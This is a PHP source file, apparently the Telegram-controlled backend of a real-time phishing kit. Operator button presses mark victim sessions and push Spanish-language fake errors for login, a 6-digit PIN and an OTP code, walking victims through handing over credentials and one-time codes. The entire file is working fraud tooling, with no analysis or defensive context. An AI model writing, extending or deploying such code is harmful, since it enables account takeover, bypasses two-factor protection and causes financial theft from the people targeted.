<?php
require_once __DIR__ . '/config.php';

$raw = @file_get_contents('php://input');
$update = json_decode(is_string($raw) ? $raw : '', true);
if (!is_array($update) || empty($update['callback_query']) || !is_array($update['callback_query'])) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$cb = $update['callback_query'];
$callbackId = isset($cb['id']) ? (string) $cb['id'] : '';
$data = isset($cb['data']) ? (string) $cb['data'] : '';
$messageId = isset($cb['message']['message_id']) ? (int) $cb['message']['message_id'] : null;

$parts = explode(':', $data, 3);
if (count($parts) !== 3 || $parts[0] !== 'action') {
    if ($callbackId !== '') {
        telegram_request('answerCallbackQuery', [
            'callback_query_id' => $callbackId,
            'text' => '⚠️ Acción no reconocida',
        ]);
    }
    echo 'OK';
    exit;
}

$action = $parts[1];
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[2]);

$sessions = load_sessions();
if (!isset($sessions[$sessionId]) || !is_array($sessions[$sessionId])) {
    if ($callbackId !== '') {
        telegram_request('answerCallbackQuery', [
            'callback_query_id' => $callbackId,
            'text' => '❌ Sesión no encontrada',
            'show_alert' => true,
        ]);
    }
    echo 'OK';
    exit;
}

$s = &$sessions[$sessionId];
if ($messageId !== null && $messageId > 0) {
    $s['telegram_message_id'] = $messageId;
}
$s['command_seq'] = ((int) ($s['command_seq'] ?? 0)) + 1;
$s['updated_at'] = date('Y-m-d H:i:s');

$feedbackText = '✅ Listo';
$statusLabel = '✅ Acción ejecutada';

switch ($action) {
    case 'error_login':
        $s['command'] = 'error_login';
        $s['status'] = 'login';
        $s['error_message'] = 'El correo electrónico o la contraseña no son correctos. Inténtalo de nuevo.';
        $feedbackText = '❌ Error login enviado';
        $statusLabel = '❌ Error login enviado';
        break;

    case 'error_pin':
        $s['command'] = 'error_pin';
        $s['status'] = 'pin';
        $s['error_message'] = 'El PIN de 6 dígitos ingresado es incorrecto. Verifica e inténtalo de nuevo.';
        $feedbackText = '🔐 Error PIN enviado';
        $statusLabel = '🔐 Error PIN enviado';
        break;

    case 'pedir_otp':
        $s['command'] = 'pedir_otp';
        $s['status'] = 'congrats_identity';
        $s['error_message'] = '';
        $feedbackText = '📲 Pedir OTP activado';
        $statusLabel = '📲 Pedir OTP (Confeti -> Identidad -> Método)';
        break;

    case 'error_otp':
        $s['command'] = 'error_otp';
        $s['status'] = 'otp_entry';
        $s['error_message'] = 'El código de verificación ingresado no es válido o ha expirado.';
        $feedbackText = '⚠️ Error OTP enviado';
        $statusLabel = '⚠️ Error OTP enviado';
        break;

    default:
        $feedbackText = '⚠️ Acción inválida';
        $statusLabel = '⚠️ Acción inválida';
        break;
}

$s['last_extra_line'] = '📡 Última acción: <b>' . htmlspecialchars($statusLabel, ENT_QUOTES, 'UTF-8') . '</b>';
$updatedMsg = build_session_telegram_text($s, $s['last_extra_line']);
sync_single_session_message($sessionId, $s, $updatedMsg);
save_sessions($sessions);

if ($callbackId !== '') {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => $feedbackText,
    ]);
}

echo 'OK';
